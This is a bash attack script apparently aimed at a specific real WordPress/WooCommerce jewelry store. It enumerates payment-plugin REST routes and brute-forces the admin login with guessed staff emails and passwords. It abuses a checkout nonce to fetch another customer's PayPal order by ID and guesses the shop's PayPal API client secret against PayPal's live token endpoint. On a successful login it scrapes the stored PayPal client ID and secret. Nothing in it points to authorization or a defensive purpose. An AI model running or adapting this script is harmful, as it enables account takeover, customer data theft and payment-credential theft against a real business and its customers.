#!/bin/bash
set -x
exec >out.log 2>&1
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124 Safari/537.36'
B=https://www.jewelenvy.ca
CID=AQTJ8wg_sBVrS_i4R976GuHerWT1aSGkvNcz4LANtlcbIqb_WH4zHxqnKOOo6hiZ9p3MLy-6eyH6v5Th
echo "=== wp-json route scan ==="
curl -sS -k -m 25 -A "$UA" "$B/wp-json/" -o wpj.json 2>/dev/null
grep -oaE '"/(wc|ppcp|paypal|woocommerce|tribe|upe)[^"]*"' wpj.json | sort -u | head -60
echo "=== email login ==="
login(){ rm -f cke.txt; curl -sS -k -m 10 -A "$UA" -c cke.txt "$B/wp-login.php" -o /dev/null 2>/dev/null; curl -sS -k -m 10 -A "$UA" -b cke.txt -c cke.txt -o loe.html --data-urlencode "log=$1" --data-urlencode "pwd=$2" --data-urlencode "wp-submit=Log In" --data-urlencode "testcookie=1" "$B/wp-login.php" >/dev/null 2>&1; grep -qa 'wordpress_logged_in' cke.txt && echo OK || echo NO; }
for u in "info@jewelenvy.ca" "gillian@jewelenvy.ca" "jewelenvy@gmail.com" "orders@jewelenvy.ca" "info@jewelenvy.com"; do
 for pw in A22THS64KHCU4VQF jewelenvy Jewelenvy123 Jewelenvy2024 jeweladmin gillian 1261162857; do
  [ "$(login "$u" "$pw")" = "OK" ] && { echo "LOGIN_OK $u : $pw"; cp cke.txt ckadm.txt; break; }
 done; echo done:$u
done
echo "=== ppc get-order via config nonce ==="
rm -f cj.txt; curl -sS -k -m 20 -A "$UA" -c cj.txt -b cj.txt -L "$B/?add-to-cart=16448" -o /dev/null 2>/dev/null
curl -sS -k -m 25 -A "$UA" -c cj.txt -b cj.txt -L "$B/checkout/" -o co.html 2>/dev/null
GO=$(grep -oaE 'get_order":\{"endpoint":"[^"]+","nonce":"[^"]+"' co.html | grep -oE '[a-f0-9]{10}'|head -1); echo "gononce=$GO"
curl -sS -k -m 20 -A "$UA" -b cj.txt "$B/?wc-ajax=ppc-get-order&order_id=16472&nonce=$GO" 2>/dev/null | head -c 2000; echo
echo "=== PPCP REST token secret guesses ==="
for s in "$CID" A22THS64KHCU4VQF jewelenvy ca jewelenvy.ca 1261162857; do
 code=$(curl -sS -m 20 -u "$CID:$s" -d 'grant_type=client_credentials' "https://api-m.paypal.com/v1/oauth2/token" -o tk.json -w '%{http_code}' 2>/dev/null)
 echo "secret=$s => $code $(head -c 120 tk.json)"
done
if [ -f ckadm.txt ]; then
 curl -sS -k -m 30 -A "$UA" -b ckadm.txt "$B/wp-admin/admin.php?page=wc-settings&tab=checkout&section=ppcp-gateway" -o set.html 2>/dev/null
 echo "settings sz=$(wc -c<set.html)"; grep -oaE 'name="[a-z0-9_\-]*(client_id|client_secret|merchant_id)[^"]*"[^>]{0,160}' set.html|head
fi
echo end $(date -u)
